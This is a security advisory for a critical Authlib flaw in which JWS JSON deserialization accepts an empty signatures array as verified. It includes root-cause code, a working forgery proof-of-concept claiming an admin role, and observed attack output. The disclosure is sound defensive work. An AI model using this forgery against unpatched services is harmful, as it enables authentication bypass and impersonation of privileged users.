---
id: "ghsa-6v38-4h7w-rj9h"
title: "GHSA-6v38-4h7w-rj9h: Authlib: empty signatures validation in JWS JSON deserialization"
aliases:
  - "GHSA-6v38-4h7w-rj9h"
  - "CVE-2026-96760"
order: 79738972
ghsa:
  id: "GHSA-6v38-4h7w-rj9h"
  severity: "CRITICAL"
  published: "2026-10-27T14:50:18Z"
  modified: "2026-10-27T14:50:18Z"
  ecosystems:
    - "PyPI"
  packages:
    - "authlib"
  cwes:
    - "CWE-347"
---

# GHSA-6v38-4h7w-rj9h: Authlib: empty signatures validation in JWS JSON deserialization

| Field | Value |
| --- | --- |
| Advisory | GHSA-6v38-4h7w-rj9h |
| Aliases | CVE-2026-96760 |
| GitHub severity | CRITICAL |
| CVSS_V3 | `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:N` |
| Weaknesses | [CWE-347](https://cwe.mitre.org/data/definitions/347.html) |
| Published | 2026-10-27T14:50:18Z |
| Modified | 2026-10-27T14:50:18Z |
| Reviewed by GitHub | 2026-10-27T14:50:18Z |
| Published by NVD | null |
| GitHub reviewed | true |
| OSV schema | 1.4.0 |

## Affected packages

Ranges list OSV events: a version is affected from each "introduced" version up to (not including) the next "fixed" version, or through "last_affected".

| Ecosystem | Package | Affected ranges | Last known affected |
| --- | --- | --- | --- |
| PyPI | authlib | introduced 0, fixed 1.9.0 | \<= 1.8.0 |

## Details

Authlib (prior to 1.9.0) contains a signature verification bypass vulnerability. The JsonWebSignature.deserialize_json() method accepts a JSON Serialization JWS object and returns the payload as successfully verified without checking for a signature and without requiring a cryptographic key.

#### Root cause

`authlib/jose/rfc7515/jws.py`, read on the installed 1.8.0 artifact:

```python
is_valid = True                        # set before anything is checked
for header_obj in obj["signatures"]:   # empty array means the body never runs
    jws_header, valid = self._validate_json_jws(...)
    if not valid:
        is_valid = False
...
if is_valid:
    return rv                          # returns the payload as verified
```

`is_valid` is initialised to `True` and only ever set to `False` from inside the loop. A JWS JSON
Serialization object whose `signatures` array is empty iterates zero times, so the flag survives and
the payload is returned as successfully verified. No key is consulted, because no signature is
examined.

#### Reproduction

```python
import base64
from authlib.jose import JsonWebSignature

def b64(b):
    return base64.urlsafe_b64encode(b).rstrip(b"=").decode()

jws = JsonWebSignature()
payload = b'{"sub":"attacker","role":"admin"}'
forged = {"payload": b64(payload), "signatures": []}

print(jws.deserialize_json(forged, key=None))
```

Observed on authlib 1.8.0, Python 3.14, clean virtualenv:

```
[A] ATTACK   general JSON, signatures:[] , key=None
    ACCEPTED  -> {'header': [], 'payload': b'{"sub":"attacker","role":"admin"}'}
[B] ATTACK   general JSON, signatures:[] , key=<real key>
    ACCEPTED  -> {'header': [], 'payload': b'{"sub":"attacker","role":"admin"}'}
[C] CONTROL+ genuine general JSON with 2 signatures, right key
    ACCEPTED (expected) payload= b'{"sub":"attacker","role":"admin"}'
[D] CONTROL- same object, first signature corrupted
    rejected (expected): BadSignatureError bad_signature:
[E] CONTROL- signatures array removed entirely (not empty, absent)
    rejected: DecodeError Missing "protected" value:
```

[C] proves the verifier works normally on a genuine object, so a deployment looks healthy. [D] proves
tampering is caught. [E] proves this is specifically the empty-array case and not a general
missing-member bug. [A] and [B] are the bypass, and [B] shows that holding the correct key does not
save a caller: the empty array is accepted either way.

For comparison, joserfc 1.7.5, the library this module's deprecation warning points users to, rejects
the identical object with `BadSignatureError`. The correct behaviour already exists in your newer
library.

#### Impact

Any relying party that calls `JsonWebSignature.deserialize_json()` on input it did not produce will
accept an attacker-authored payload as signed. Where that payload carries identity or authorisation
claims, this is a complete authentication bypass by an unauthenticated remote caller with no key
material. 

#### What would fix it

In `_deserialize_json`, reject an empty `signatures` array before the loop, or initialise the flag
from the signature count, for example `is_valid = len(obj["signatures"]) > 0`. Pull request #938
proposes the same thing.

## References

- WEB: <https://github.com/authlib/authlib/security/advisories/GHSA-6v38-4h7w-rj9h>
- ADVISORY: <https://nvd.nist.gov/vuln/detail/CVE-2026-96760>
- WEB: <https://github.com/authlib/authlib/pull/938>
- WEB: <https://github.com/authlib/authlib/commit/6c11a02da8730914cea08ec195f1108a40dc6733>
- PACKAGE: <https://github.com/authlib/authlib>
- WEB: <https://github.com/authlib/authlib/releases/tag/v1.9.0>
- WEB: <https://kb.cert.org/vuls/id/762428>
- WEB: <https://www.kb.cert.org/vuls/id/762428>
